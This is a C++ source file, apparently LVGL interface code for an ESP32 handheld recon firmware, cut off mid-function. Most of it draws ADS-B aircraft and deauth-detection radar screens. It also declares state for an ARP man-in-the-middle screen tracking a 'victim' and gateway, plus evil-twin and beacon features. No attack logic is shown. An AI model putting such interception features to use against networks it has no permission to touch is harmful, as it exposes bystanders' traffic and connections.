#include "recon_app.h"
#include <LilyGoLib.h>
#include <cstdio>
#include <vector>
#include <string>
#include "../config.h"
#include "../ui/theme.h"
#include "../hal/haptic.h"
#include "../hal/recon_service.h"
#include "../hal/arp_mitm.h"
#include "../hal/time_sync.h"
#include <SD.h>
#include "../hal/audio_record.h"
#include <cmath>
#include <cstring>
#include "app_common.h"
#include <Preferences.h>
#include <WiFi.h>
#include <HTTPClient.h>
#include "../web/web_server.h"

static void led_restore_wifi_state();

static lv_obj_t  *ip_trc_input_modal  = nullptr;
static lv_obj_t  *ip_trc_result_modal = nullptr;
static lv_obj_t  *ip_trc_ta           = nullptr;
static lv_obj_t  *ip_trc_ip_bar_lbl   = nullptr;
static lv_obj_t  *ip_trc_status_lbl   = nullptr;
static String     ip_trc_csv          = "";
static bool       ip_trc_wifi_we_connected = false;

static lv_obj_t*   mitm_overlay         = nullptr;
static lv_obj_t*   mitm_lbl_victim      = nullptr;
static lv_obj_t*   mitm_lbl_gw          = nullptr;
static lv_obj_t*   mitm_lbl_stats       = nullptr;
static lv_obj_t*   mitm_lbl_log         = nullptr;
static lv_obj_t*   mitm_btn_startstop   = nullptr;
static lv_obj_t*   mitm_lbl_btn         = nullptr;
static lv_obj_t*   mitm_btn_block       = nullptr;
static lv_obj_t*   mitm_lbl_block       = nullptr;
static lv_obj_t*   mitm_btn_block_grp   = nullptr;
static lv_obj_t*   mitm_lbl_block_grp   = nullptr;
static lv_timer_t* mitm_update_timer    = nullptr;
static char mitm_victim_ip[16]  = "";
static char mitm_victim_mac[18] = "";
static char mitm_gw_ip[16]      = "";
static char mitm_gw_mac[18]     = "";
static char mitm_log_buf[512]   = "AWAITING TRAFFIC...\n";

static lv_obj_t *scr = nullptr;
static lv_obj_t *lbl_status = nullptr;
static lv_obj_t *cont_results = nullptr;
static lv_obj_t *lbl_results = nullptr;

static lv_obj_t *ble_radar_overlay = nullptr;
static lv_obj_t *ble_radar_lbl_name = nullptr;
static lv_obj_t *ble_radar_lbl_mac = nullptr;
static lv_obj_t *ble_radar_bar_cont = nullptr;
static lv_obj_t *ble_radar_bar_fill = nullptr;
static lv_obj_t *ble_radar_lbl_bar_text = nullptr;
static lv_obj_t *ble_radar_lbl_dist = nullptr;
static lv_obj_t *ble_radar_cont_log = nullptr;
static lv_obj_t *ble_radar_lbl_log = nullptr;
static lv_timer_t *ble_radar_timer = nullptr;
static char ble_radar_log_buf[1024] = "";

static char ble_radar_target_mac[18] = "";
static char ble_radar_target_name[33] = "";
static char ble_radar_target_type[32] = "";
static int  ble_radar_last_rssi = -80;
static bool ble_radar_is_wifi = false;

static lv_obj_t *ble_select_modal = nullptr;

#define G  lv_color_hex(PIPBOY_GREEN)
#define D  lv_color_hex(PIPBOY_GREEN_DIM)
#define BG lv_color_hex(PIPBOY_BG)
#define RC_G theme_color_recolor_str
#define RC_D theme_color_dim_recolor_str

static char et_sel_ssid[33] = "";
static char et_sel_bssid[18] = "";
static int et_sel_channel = 1;

static char beacon_names[BEACON_SSID_COUNT][BEACON_SSID_LEN];

struct AirportPreset {
    const char* name;
    const char* tz_match;
    double lat;
    double lon;
};

static const AirportPreset airport_db[] = {
    {"London (LHR)",         "GMT0",   51.4700,  -0.4543},
    {"Dublin (DUB)",         "GMT0",   53.4213,  -6.2700},
    {"Lisbon (LIS)",         "GMT0",   38.7742,  -9.1342},
    {"Paris (CDG)",          "GMT-1",  49.0097,   2.5479},
    {"Berlin (BER)",         "GMT-1",  52.3667,  13.5033},
    {"Rome (FCO)",           "GMT-1",  41.8003,  12.2389},
    {"Amsterdam (AMS)",      "GMT-1",  52.3086,   4.7639},
    {"Madrid (MAD)",         "GMT-1",  40.4719,  -3.5626},
    {"Athens (ATH)",         "GMT-2",  37.9356,  23.9484},
    {"Cairo (CAI)",          "GMT-2",  30.1219,  31.4056},
    {"Johannesburg (JNB)",   "GMT-2", -26.1392,  28.2460},
    {"Istanbul (IST)",       "GMT-3",  41.2631,  28.7412},
    {"Ankara (ESB)",         "GMT-3",  40.1281,  32.9951},
    {"Izmir (ADB)",          "GMT-3",  38.2924,  27.1570},
    {"Moscow (SVO)",         "GMT-3",  55.9726,  37.4146},
    {"Riyadh (RUH)",         "GMT-3",  24.9576,  46.6988},
    {"Dubai (DXB)",          "GST-4",  25.2532,  55.3657},
    {"Abu Dhabi (AUH)",      "GST-4",  24.4330,  54.6511},
    {"Baku (GYD)",           "GST-4",  40.4675,  50.0467},
    {"Karachi (KHI)",        "GMT-5",  24.9065,  67.1608},
    {"Lahore (LHE)",         "GMT-5",  31.5216,  74.4036},
    {"Mumbai (BOM)",         "GMT-5:30", 19.0896, 72.8656},
    {"Delhi (DEL)",          "GMT-5:30", 28.5665, 77.1031},
    {"Dhaka (DAC)",          "GMT-6",  23.8433,  90.3978},
    {"Bangkok (BKK)",        "GMT-7",  13.6811, 100.7472},
    {"Jakarta (CGK)",        "GMT-7",  -6.1256, 106.6559},
    {"Singapore (SIN)",      "GMT-8",   1.3644, 103.9915},
    {"Beijing (PEK)",        "GMT-8",  40.0799, 116.5846},
    {"Hong Kong (HKG)",      "GMT-8",  22.3080, 113.9185},
    {"Tokyo (HND)",          "GMT-9",  35.5494, 139.7798},
    {"Seoul (ICN)",          "GMT-9",  37.4602, 126.4407},
    {"Sydney (SYD)",         "GMT-10", -33.9461, 151.1772},
    {"Auckland (AKL)",       "GMT-12", -37.0082, 174.7917},
    {"New York (JFK)",       "GMT+5",  40.6398, -73.7789},
    {"Los Angeles (LAX)",    "GMT+8",  33.9416, -118.4085},
    {"Chicago (ORD)",        "GMT+6",  41.9742, -87.9073},
    {"Miami (MIA)",          "GMT+5",  25.7959, -80.2870},
    {"Toronto (YYZ)",        "GMT+5",  43.6777, -79.6248},
    {"Sao Paulo (GRU)",      "GMT+3", -23.4356, -46.4731},
    {"Mexico City (MEX)",    "GMT+6",  19.4363, -99.0721},
};

static const int AIRPORT_DB_COUNT = (int)(sizeof(airport_db) / sizeof(airport_db[0]));

static lv_obj_t* adsb_overlay    = nullptr;
static lv_obj_t* adsb_lbl_title  = nullptr;
#define ADSB_SWEEP_TRAILS 5
static lv_obj_t* adsb_sweep_lines[ADSB_SWEEP_TRAILS] = {};
static lv_point_precise_t adsb_sweep_trail_pts[ADSB_SWEEP_TRAILS][2];
static lv_obj_t* adsb_ac_dots[4]     = {nullptr, nullptr, nullptr, nullptr};
static lv_obj_t* adsb_col_panels[4]  = {nullptr, nullptr, nullptr, nullptr};
static lv_obj_t* adsb_col_lbls[4]    = {nullptr, nullptr, nullptr, nullptr};
static lv_timer_t* adsb_radar_timer  = nullptr;
static lv_timer_t* adsb_update_timer = nullptr;
static float adsb_sweep_angle = 0.0f;
static char adsb_airport_label[32] = "";

static lv_obj_t* deauth_radar_overlay = nullptr;
static lv_obj_t* deauth_radar_title = nullptr;
#define DEAUTH_SWEEP_TRAILS 5
static lv_obj_t* deauth_radar_sweep_lines[DEAUTH_SWEEP_TRAILS] = {};
static lv_point_precise_t deauth_radar_sweep_trail_pts[DEAUTH_SWEEP_TRAILS][2];
static float deauth_radar_sweep_angle = 0.0f;
static lv_timer_t* deauth_radar_timer = nullptr;
static lv_obj_t* deauth_radar_dots[5] = {nullptr, nullptr, nullptr, nullptr, nullptr};
static lv_obj_t* deauth_channel_bars[13] = {};
static lv_obj_t* deauth_channel_bg_bars[13] = {};
static lv_obj_t* deauth_terminal_panel = nullptr;
static lv_obj_t* deauth_terminal_lbl = nullptr;
static lv_obj_t* deauth_btn_shield = nullptr;
static lv_obj_t* deauth_lbl_shield = nullptr;

struct AdsbColumnState {
    char flight[16];
    uint32_t last_seen;
    lv_color_t color;
    lv_color_t border_color;
};
static AdsbColumnState adsb_col_states[4] = {
    {"", 0, lv_color_hex(0x00FF66), lv_color_hex(0x003311)},
    {"", 0, lv_color_hex(0xFFB300), lv_color_hex(0x332200)},
    {"", 0, lv_color_hex(0x00E5FF), lv_color_hex(0x002B33)},
    {"", 0, lv_color_hex(0xE040FB), lv_color_hex(0x2B0033)}
};

#ifdef ARDUINO_T_EMBED_CC1101
#define ADSB_CX 74
#define ADSB_CY 94
#define ADSB_R  60
#define ADSB_DOT_SZ 8
#define DEAUTH_CX 58
#define DEAUTH_CY 94
#define DEAUTH_R  50
#define DEAUTH_DOT_SZ 8
#define DEAUTH_EQ_X 118
#define DEAUTH_EQ_STEP 15
#define DEAUTH_EQ_YBOT 72
#define DEAUTH_EQ_H 46
#else
#define ADSB_CX 205
#define ADSB_CY 185
#define ADSB_R  115
#define ADSB_DOT_SZ 12
#define DEAUTH_CX 110
#define DEAUTH_CY 145
#define DEAUTH_R  80
#define DEAUTH_DOT_SZ 10
#define DEAUTH_EQ_X 215
#define DEAUTH_EQ_STEP 13
#define DEAUTH_EQ_YBOT 225
#define DEAUTH_EQ_H 150
#endif

static lv_obj_t* create_modal(const char* title_text) {
    lv_obj_t* modal = lv_obj_create(scr);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_remove_style_all(modal);
    lv_obj_set_size(modal, 316, 164);
    lv_obj_align(modal, LV_ALIGN_CENTER, 0, 0);
    lv_obj_set_style_bg_color(modal, BG, 0);
    lv_obj_set_style_bg_opa(modal, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(modal, G, 0);
    lv_obj_set_style_border_width(modal, 1, 0);
    lv_obj_set_style_radius(modal, 4, 0);
    lv_obj_set_style_pad_all(modal, 2, 0);
    lv_obj_clear_flag(modal, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t* lbl = lv_label_create(modal);
    lv_label_set_text(lbl, title_text);
    lv_obj_set_style_text_color(lbl, G, 0);
    lv_obj_set_style_text_font(lbl, &tembed_font_bold_12, 0);
    lv_obj_align(lbl, LV_ALIGN_TOP_MID, 0, 1);
#else
    lv_obj_set_size(modal, 390, 440);
    lv_obj_align(modal, LV_ALIGN_CENTER, 0, 0);
    lv_obj_set_style_bg_color(modal, BG, 0);
    lv_obj_set_style_border_color(modal, G, 0);
    lv_obj_set_style_border_width(modal, 2, 0);
    lv_obj_set_style_radius(modal, 0, 0);

    lv_obj_t* lbl = lv_label_create(modal);
    lv_label_set_text(lbl, title_text);
    lv_obj_set_style_text_color(lbl, G, 0);
    lv_obj_set_style_text_font(lbl, &lv_font_montserrat_18, 0);
    lv_obj_align(lbl, LV_ALIGN_TOP_MID, 0, -10);
#endif

    return modal;
}

static lv_obj_t* make_btn(lv_obj_t *par, int x, int y, int w, int h, const char *txt, lv_event_cb_t cb) {
    lv_obj_t *btn = lv_button_create(par);
    lv_obj_set_size(btn, w, h); lv_obj_set_pos(btn, x, y);
    lv_obj_set_style_bg_color(btn, BG, 0);
    lv_obj_set_style_border_color(btn, G, 0);
    lv_obj_set_style_border_width(btn, 1, 0);
    style_button_by_position(btn, y, h);
    lv_obj_add_event_cb(btn, cb, LV_EVENT_CLICKED, nullptr);
    lv_obj_t *l = lv_label_create(btn);
    lv_label_set_text(l, txt);
    lv_obj_set_style_text_color(l, G, 0);
    lv_obj_center(l);
    return btn;
}

static void wifi_scan_cb(lv_event_t *e) { (void)e; haptic_click(); recon_request_wifi_scan(); }
static void ble_scan_cb(lv_event_t *e)  { (void)e; haptic_click(); recon_request_ble_scan(10); }
static bool arp_scan_was_running = false;
static void stop_cb(lv_event_t *e) {
    (void)e; haptic_click();
    arp_scan_was_running = false;
    recon_request_stop();
    audio_rec_stop();
}

static void adsb_destroy_overlay(void) {
    if (adsb_radar_timer)  { lv_timer_delete(adsb_radar_timer);  adsb_radar_timer  = nullptr; }
    if (adsb_update_timer) { lv_timer_delete(adsb_update_timer); adsb_update_timer = nullptr; }
    if (adsb_overlay)      { lv_obj_delete(adsb_overlay);        adsb_overlay      = nullptr; }
    adsb_lbl_title = nullptr;
    for (int i = 0; i < 4; i++) {
        adsb_ac_dots[i] = nullptr;
        adsb_col_panels[i] = nullptr;
        adsb_col_lbls[i] = nullptr;
        adsb_col_states[i].flight[0] = '\0';
        adsb_col_states[i].last_seen = 0;
    }
    for (int i = 0; i < ADSB_SWEEP_TRAILS; i++) {
        adsb_sweep_lines[i] = nullptr;
    }
    if (scr) {
        lv_obj_invalidate(scr);
    }
}

static void adsb_close_cb(lv_event_t *e) {
    (void)e; haptic_click();
    recon_request_stop();
    adsb_destroy_overlay();
}

static void adsb_render_page(void) {
    if (!adsb_col_lbls[0] || !adsb_lbl_title) return;

    int bg_count = recon_get_adsb_aircraft_count();
    char title_buf[80];
    if (bg_count == 0) {
        snprintf(title_buf, sizeof(title_buf), "%s: %s", adsb_airport_label, recon_get_adsb_status());
    } else {
        snprintf(title_buf, sizeof(title_buf), "[ ADS-B ] %s (%d)", adsb_airport_label, bg_count);
    }
    lv_label_set_text(adsb_lbl_title, title_buf);
    uint32_t now = millis();

    for (int i = 0; i < bg_count && i < 4; i++) {
        const AdsbAircraft* ac = recon_get_adsb_aircraft(i);
        if (!ac) continue;

        int slot = -1;
        for (int s = 0; s < 4; s++) {
            if (adsb_col_states[s].flight[0] != '\0' && strcmp(adsb_col_states[s].flight, ac->flight) == 0) {
                slot = s;
                break;
            }
        }

        if (slot == -1) {
            for (int s = 0; s < 4; s++) {
                if (adsb_col_states[s].flight[0] == '\0' || (now - adsb_col_states[s].last_seen > 15000)) {
                    slot = s;
                    strncpy(adsb_col_states[s].flight, ac->flight, sizeof(adsb_col_states[s].flight)-1);
                    adsb_col_states[s].flight[sizeof(adsb_col_states[s].flight)-1] = '\0';
                    break;
                }
            }
        }

        if (slot != -1) {
            adsb_col_states[slot].last_seen = now;
        }
    }

    const char* hex_colors[] = {"00FF66", "FFB300", "00E5FF", "E040FB"};
    bool any_emerg = false;

    for (int slot = 0; slot < 4; slot++) {
        if (adsb_col_states[slot].flight[0] == '\0' || (now - adsb_col_states[slot].last_seen > 15000)) {
            adsb_col_states[slot].flight[0] = '\0';
            if (adsb_col_panels[slot]) {
                lv_obj_set_style_border_color(adsb_col_panels[slot], lv_color_hex(0x222222), 0);
            }
            if (adsb_col_lbls[slot]) {
                lv_label_set_text(adsb_col_lbls[slot], "[EMPTY]\n---\n---\n---");
                lv_obj_set_style_text_color(adsb_col_lbls[slot], lv_color_hex(0x555555), 0);
            }
            if (adsb_ac_dots[slot]) {
                lv_obj_add_flag(adsb_ac_dots[slot], LV_OBJ_FLAG_HIDDEN);
            }
        } else {
            const AdsbAircraft* found_ac = nullptr;
            for (int i = 0; i < bg_count; i++) {
                const AdsbAircraft* ac = recon_get_adsb_aircraft(i);
                if (ac && strcmp(ac->flight, adsb_col_states[slot].flight) == 0) {
                    found_ac = ac;
                    break;
                }
            }

            if (found_ac) {
                if (strcmp(found_ac->squawk, "7500") == 0 || strcmp(found_ac->squawk, "7600") == 0 || strcmp(found_ac->squawk, "7700") == 0 || strcmp(found_ac->emergency, "none") != 0) {
                    any_emerg = true;
                }

                if (adsb_col_panels[slot]) {
                    lv_obj_set_style_border_color(adsb_col_panels[slot], adsb_col_states[slot].border_color, 0);
                }

                if (adsb_col_lbls[slot]) {
                    char text_buf[128];
                    snprintf(text_buf, sizeof(text_buf),
                             "#%s %s\n"
                             "%.1f km\n"
                             "%d ft\n"
                             "%.0f kt#",
                             hex_colors[slot], found_ac->flight,
                             found_ac->distance,
                             found_ac->alt_baro,
                             (double)found_ac->gs);
                    lv_label_set_recolor(adsb_col_lbls[slot], true);
                    lv_label_set_text(adsb_col_lbls[slot], text_buf);
                }

                if (adsb_ac_dots[slot]) {
                    float pixel_dist = (found_ac->distance / 50.0f) * (float)ADSB_R;
                    if (pixel_dist > (float)ADSB_R) pixel_dist = (float)ADSB_R;

                    float angle_rad = (found_ac->bearing - 90.0f) * (float)M_PI / 180.0f;
                    int ac_x = ADSB_CX + (int)(pixel_dist * cosf(angle_rad));
                    int ac_y = ADSB_CY + (int)(pixel_dist * sinf(angle_rad));

                    lv_obj_set_pos(adsb_ac_dots[slot], ac_x - ADSB_DOT_SZ / 2, ac_y - ADSB_DOT_SZ / 2);
                }
            } else {
                if (adsb_col_panels[slot]) {
                    lv_obj_set_style_border_color(adsb_col_panels[slot], lv_color_hex(0x444444), 0);
                }
            }
        }
    }

    lv_obj_set_style_text_color(adsb_lbl_title, any_emerg ? lv_color_hex(0xFF3300) : G, 0);
}

static void adsb_radar_cb(lv_timer_t*) {
    for (int i = ADSB_SWEEP_TRAILS - 1; i > 0; i--) {
        adsb_sweep_trail_pts[i][0] = adsb_sweep_trail_pts[i-1][0];
        adsb_sweep_trail_pts[i][1] = adsb_sweep_trail_pts[i-1][1];
        if (adsb_sweep_lines[i]) {
            lv_line_set_points(adsb_sweep_lines[i], adsb_sweep_trail_pts[i], 2);
        }
    }

    adsb_sweep_angle += 3.5f; if (adsb_sweep_angle >= 360.0f) adsb_sweep_angle -= 360.0f;
    static const int CX=ADSB_CX, CY=ADSB_CY, R=ADSB_R;
    float rad = (adsb_sweep_angle - 90.0f) * (float)M_PI / 180.0f;
    adsb_sweep_trail_pts[0][0].x = CX; adsb_sweep_trail_pts[0][0].y = CY;
    adsb_sweep_trail_pts[0][1].x = (lv_value_precise_t)(CX + R * cosf(rad));
    adsb_sweep_trail_pts[0][1].y = (lv_value_precise_t)(CY + R * sinf(rad));
    if (adsb_sweep_lines[0]) {
        lv_line_set_points(adsb_sweep_lines[0], adsb_sweep_trail_pts[0], 2);
    }

    static int blink_cnt = 0;
    blink_cnt++;
    uint32_t now = millis();
    for (int s = 0; s < 4; s++) {
        if (adsb_ac_dots[s]) {
            if (adsb_col_states[s].flight[0] != '\0' && (now - adsb_col_states[s].last_seen <= 15000)) {
                if (blink_cnt % 10 == 0) {
                    if (lv_obj_has_flag(adsb_ac_dots[s], LV_OBJ_FLAG_HIDDEN)) {
                        lv_obj_clear_flag(adsb_ac_dots[s], LV_OBJ_FLAG_HIDDEN);
                    } else {
                        lv_obj_add_flag(adsb_ac_dots[s], LV_OBJ_FLAG_HIDDEN);
                    }
                }
            } else {
                lv_obj_add_flag(adsb_ac_dots[s], LV_OBJ_FLAG_HIDDEN);
            }
        }
    }
}

static void adsb_update_cb(lv_timer_t*) { adsb_render_page(); }

static void adsb_open_overlay(const char* airport_name, double lat, double lon) {
    adsb_destroy_overlay();
    adsb_sweep_angle = 0.0f;
    strncpy(adsb_airport_label, airport_name, sizeof(adsb_airport_label)-1);

    adsb_overlay = lv_obj_create(scr);
    lv_obj_remove_style_all(adsb_overlay);
    lv_obj_set_size(adsb_overlay, SCREEN_WIDTH, SCREEN_HEIGHT);
    lv_obj_set_pos(adsb_overlay, 0, 0);
    lv_obj_set_style_bg_color(adsb_overlay, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(adsb_overlay, LV_OPA_COVER, 0);
    lv_obj_clear_flag(adsb_overlay, LV_OBJ_FLAG_SCROLLABLE);

    static const int CX=ADSB_CX, CY=ADSB_CY, R=ADSB_R;

    adsb_lbl_title = lv_label_create(adsb_overlay);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_style_text_font(adsb_lbl_title, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(adsb_lbl_title, G, 0);
    lv_obj_set_pos(adsb_lbl_title, 4, 4);

    lv_obj_t* btn_close = lv_button_create(adsb_overlay);
    lv_obj_set_size(btn_close, 54, 18);
    lv_obj_set_pos(btn_close, 262, 2);
    lv_obj_set_style_bg_color(btn_close, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_close, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_border_width(btn_close, 1, 0);
    lv_obj_set_style_radius(btn_close, 4, 0);
    lv_obj_set_style_pad_all(btn_close, 0, 0);
    lv_obj_add_event_cb(btn_close, adsb_close_cb, LV_EVENT_CLICKED, nullptr);
    tembed_style_focus(btn_close);
    lv_obj_t* cl = lv_label_create(btn_close);
    lv_label_set_text(cl, "CLOSE");
    lv_obj_set_style_text_color(cl, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(cl, &tembed_font_bold_12, 0);
    lv_obj_center(cl);
#else
    lv_obj_set_style_text_font(adsb_lbl_title, &lv_font_montserrat_18, 0);
    lv_obj_set_style_text_color(adsb_lbl_title, G, 0);
    lv_obj_align(adsb_lbl_title, LV_ALIGN_TOP_MID, 0, SAFE_TOP + 8);

    lv_obj_t* btn_close = lv_button_create(adsb_overlay);
    lv_obj_set_size(btn_close, 90, 40);
    lv_obj_set_pos(btn_close, 410 - SAFE_RIGHT - 90, SAFE_TOP + 2);
    lv_obj_set_style_bg_color(btn_close, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_close, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_border_width(btn_close, 1, 0);
    lv_obj_set_style_radius(btn_close, 8, 0);
    lv_obj_add_event_cb(btn_close, adsb_close_cb, LV_EVENT_CLICKED, nullptr);
    lv_obj_t* cl = lv_label_create(btn_close);
    lv_label_set_text(cl, "CLOSE");
    lv_obj_set_style_text_color(cl, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(cl, &lv_font_montserrat_14, 0);
    lv_obj_center(cl);
#endif

    lv_obj_t *radar_bg = lv_obj_create(adsb_overlay);
    lv_obj_remove_style_all(radar_bg);
    lv_obj_set_size(radar_bg, R * 2, R * 2);
    lv_obj_set_pos(radar_bg, CX - R, CY - R);
    lv_obj_set_style_bg_color(radar_bg, G, 0);
    lv_obj_set_style_bg_opa(radar_bg, 15, 0);
    lv_obj_set_style_radius(radar_bg, LV_RADIUS_CIRCLE, 0);
    lv_obj_clear_flag(radar_bg, LV_OBJ_FLAG_CLICKABLE);

    for (int i = 0; i < 3; i++) {
        int size = (R * 2) * (i + 1) / 3;
        lv_obj_t* ring = lv_arc_create(adsb_overlay);
        lv_obj_remove_style_all(ring);
        lv_arc_set_bg_angles(ring, 0, 360);
        lv_obj_set_size(ring, size, size);
        lv_obj_set_style_arc_width(ring, 1, LV_PART_MAIN);
        lv_obj_set_style_arc_color(ring, G, LV_PART_MAIN);
        lv_obj_set_style_arc_opa(ring, 180 - i * 50, LV_PART_MAIN);
        lv_obj_set_pos(ring, CX - size / 2, CY - size / 2);
        lv_obj_clear_flag(ring, LV_OBJ_FLAG_CLICKABLE);
    }

    static lv_point_precise_t cv[2] = {{CX, CY - R}, {CX, CY + R}};
    lv_obj_t* lv = lv_line_create(adsb_overlay);
    lv_line_set_points(lv, cv, 2);
    lv_obj_set_style_line_color(lv, G, 0);
    lv_obj_set_style_line_width(lv, 1, 0);
    lv_obj_set_style_line_opa(lv, 80, 0);

    static lv_point_precise_t ch[2] = {{CX - R, CY}, {CX + R, CY}};
    lv_obj_t* lh = lv_line_create(adsb_overlay);
    lv_line_set_points(lh, ch, 2);
    lv_obj_set_style_line_color(lh, G, 0);
    lv_obj_set_style_line_width(lh, 1, 0);
    lv_obj_set_style_line_opa(lh, 80, 0);

    for (int i = 0; i < ADSB_SWEEP_TRAILS; i++) {
        adsb_sweep_lines[i] = lv_line_create(adsb_overlay);
        adsb_sweep_trail_pts[i][0] = {CX, CY};
        adsb_sweep_trail_pts[i][1] = {CX, CY};
        lv_line_set_points(adsb_sweep_lines[i], adsb_sweep_trail_pts[i], 2);

        if (i == 0) {
            lv_obj_set_style_line_width(adsb_sweep_lines[i], 3, 0);
            lv_obj_set_style_line_color(adsb_sweep_lines[i], G, 0);
            lv_obj_set_style_line_opa(adsb_sweep_lines[i], 255, 0);
        } else {
            lv_obj_set_style_line_width(adsb_sweep_lines[i], 4, 0);
            lv_obj_set_style_line_color(adsb_sweep_lines[i], D, 0);

            float factor = (float)(ADSB_SWEEP_TRAILS - i) / ADSB_SWEEP_TRAILS;
            uint8_t line_opa = (uint8_t)(160.0f * factor * factor);
            lv_obj_set_style_line_opa(adsb_sweep_lines[i], line_opa, 0);
        }
    }

    lv_obj_t* dot = lv_obj_create(adsb_overlay);
    lv_obj_set_size(dot, 6, 6);
    lv_obj_set_pos(dot, CX-3, CY-3);
    lv_obj_set_style_bg_color(dot, G, 0);
    lv_obj_set_style_radius(dot, LV_RADIUS_CIRCLE, 0);
    lv_obj_set_style_border_width(dot, 0, 0);
    lv_obj_clear_flag(dot, LV_OBJ_FLAG_CLICKABLE);

    for (int i = 0; i < 4; i++) {
        adsb_ac_dots[i] = lv_obj_create(adsb_overlay);
        lv_obj_set_size(adsb_ac_dots[i], ADSB_DOT_SZ, ADSB_DOT_SZ);
        lv_obj_set_style_bg_color(adsb_ac_dots[i], adsb_col_states[i].color, 0);
        lv_obj_set_style_radius(adsb_ac_dots[i], LV_RADIUS_CIRCLE, 0);
        lv_obj_set_style_border_color(adsb_ac_dots[i], G, 0);
        lv_obj_set_style_border_width(adsb_ac_dots[i], 1, 0);
        lv_obj_clear_flag(adsb_ac_dots[i], LV_OBJ_FLAG_CLICKABLE);
        lv_obj_add_flag(adsb_ac_dots[i], LV_OBJ_FLAG_HIDDEN);
    }

#ifdef ARDUINO_T_EMBED_CC1101
    for (int i = 0; i < 4; i++) {
        int col = i % 2;
        int row = i / 2;
        adsb_col_panels[i] = lv_obj_create(adsb_overlay);
        lv_obj_set_size(adsb_col_panels[i], 83, 66);
        lv_obj_set_pos(adsb_col_panels[i], 144 + col * 87, 24 + row * 70);
        lv_obj_set_style_bg_color(adsb_col_panels[i], BG, 0);
        lv_obj_set_style_border_color(adsb_col_panels[i], lv_color_hex(0x222222), 0);
        lv_obj_set_style_border_width(adsb_col_panels[i], 1, 0);
        lv_obj_set_style_radius(adsb_col_panels[i], 4, 0);
        lv_obj_set_style_pad_all(adsb_col_panels[i], 2, 0);
        lv_obj_clear_flag(adsb_col_panels[i], LV_OBJ_FLAG_SCROLLABLE);

        adsb_col_lbls[i] = lv_label_create(adsb_col_panels[i]);
        lv_obj_set_width(adsb_col_lbls[i], 77);
        lv_obj_set_pos(adsb_col_lbls[i], 1, 1);
        lv_obj_set_style_text_font(adsb_col_lbls[i], &tembed_font_bold_12, 0);
        lv_obj_set_style_text_color(adsb_col_lbls[i], lv_color_hex(0x555555), 0);
        lv_label_set_long_mode(adsb_col_lbls[i], LV_LABEL_LONG_WRAP);
        lv_label_set_text(adsb_col_lbls[i], "[EMPTY]\n---\n---\n---");
    }
    tembed_focus_obj(btn_close);
#else
    static lv_point_precise_t sp[2] = {{SAFE_LEFT, 305}, {(lv_value_precise_t)(410-SAFE_RIGHT), 305}};
    lv_obj_t* sep = lv_line_create(adsb_overlay);
    lv_line_set_points(sep, sp, 2);
    lv_obj_set_style_line_color(sep, D, 0);
    lv_obj_set_style_line_width(sep, 1, 0);

    int col_width = 93;
    int col_height = 135;
    int spacing = 6;
    int start_y = 312;

    for (int i = 0; i < 4; i++) {
        adsb_col_panels[i] = lv_obj_create(adsb_overlay);
        lv_obj_set_size(adsb_col_panels[i], col_width, col_height);
        lv_obj_set_pos(adsb_col_panels[i], SAFE_LEFT + i * (col_width + spacing), start_y);
        lv_obj_set_style_bg_color(adsb_col_panels[i], BG, 0);
        lv_obj_set_style_border_color(adsb_col_panels[i], lv_color_hex(0x222222), 0);
        lv_obj_set_style_border_width(adsb_col_panels[i], 1, 0);
        lv_obj_set_style_radius(adsb_col_panels[i], 4, 0);
        lv_obj_clear_flag(adsb_col_panels[i], LV_OBJ_FLAG_SCROLLABLE);

        adsb_col_lbls[i] = lv_label_create(adsb_col_panels[i]);
        lv_obj_set_width(adsb_col_lbls[i], col_width - 4);
        lv_obj_set_pos(adsb_col_lbls[i], 2, 2);
        lv_obj_set_style_text_font(adsb_col_lbls[i], &lv_font_montserrat_16, 0);
        lv_obj_set_style_text_color(adsb_col_lbls[i], lv_color_hex(0x555555), 0);
        lv_label_set_long_mode(adsb_col_lbls[i], LV_LABEL_LONG_WRAP);
        lv_label_set_text(adsb_col_lbls[i], "[EMPTY]\n---\n---\n---");
    }
#endif

    adsb_radar_timer  = lv_timer_create(adsb_radar_cb,  30,  nullptr);
    adsb_update_timer = lv_timer_create(adsb_update_cb, 500, nullptr);
    recon_request_adsb_track(lat, lon, airport_name);
    adsb_render_page();
}

static void deauth_radar_destroy_overlay(void);

static void deauth_radar_close_cb(lv_event_t *e) {
    (void)e; haptic_click();
    recon_request_stop();
    deauth_radar_destroy_overlay();
}

static void deauth_radar_shield_toggle_cb(lv_event_t *e) {
    (void)e; haptic_click();
    bool cur = recon_is_deauth_shield_active();
    recon_set_deauth_shield(!cur);
    if (deauth_lbl_shield && deauth_btn_shield) {
        if (!cur) {
            lv_label_set_text(deauth_lbl_shield, "[ SHIELD: ACTIVE ]");
            lv_obj_set_style_text_color(deauth_lbl_shield, lv_color_hex(0x00FF66), 0);
            lv_obj_set_style_border_color(deauth_btn_shield, lv_color_hex(0x00FF66), 0);
        } else {
            lv_label_set_text(deauth_lbl_shield, "[ SHIELD: PASSIVE ]");
            lv_obj_set_style_text_color(deauth_lbl_shield, lv_color_hex(0x888888), 0);
            lv_obj_set_style_border_color(deauth_btn_shield, lv_color_hex(0x555555), 0);
        }
    }
}

static void deauth_radar_destroy_overlay(void) {
    if (deauth_radar_timer) {
        lv_timer_delete(deauth_radar_timer);
        deauth_radar_timer = nullptr;
    }
    if (deauth_radar_overlay) {
        lv_obj_delete(deauth_radar_overlay);
        deauth_radar_overlay = nullptr;
    }
    deauth_radar_title = nullptr;
    deauth_terminal_panel = nullptr;
    deauth_terminal_lbl = nullptr;
    deauth_btn_shield = nullptr;
    deauth_lbl_shield = nullptr;
    for (int i = 0; i < DEAUTH_SWEEP_TRAILS; i++) {
        deauth_radar_sweep_lines[i] = nullptr;
    }
    for (int i = 0; i < 5; i++) {
        deauth_radar_dots[i] = nullptr;
    }
    for (int i = 0; i < 13; i++) {
        deauth_channel_bars[i] = nullptr;
        deauth_channel_bg_bars[i] = nullptr;
    }
    if (scr) {
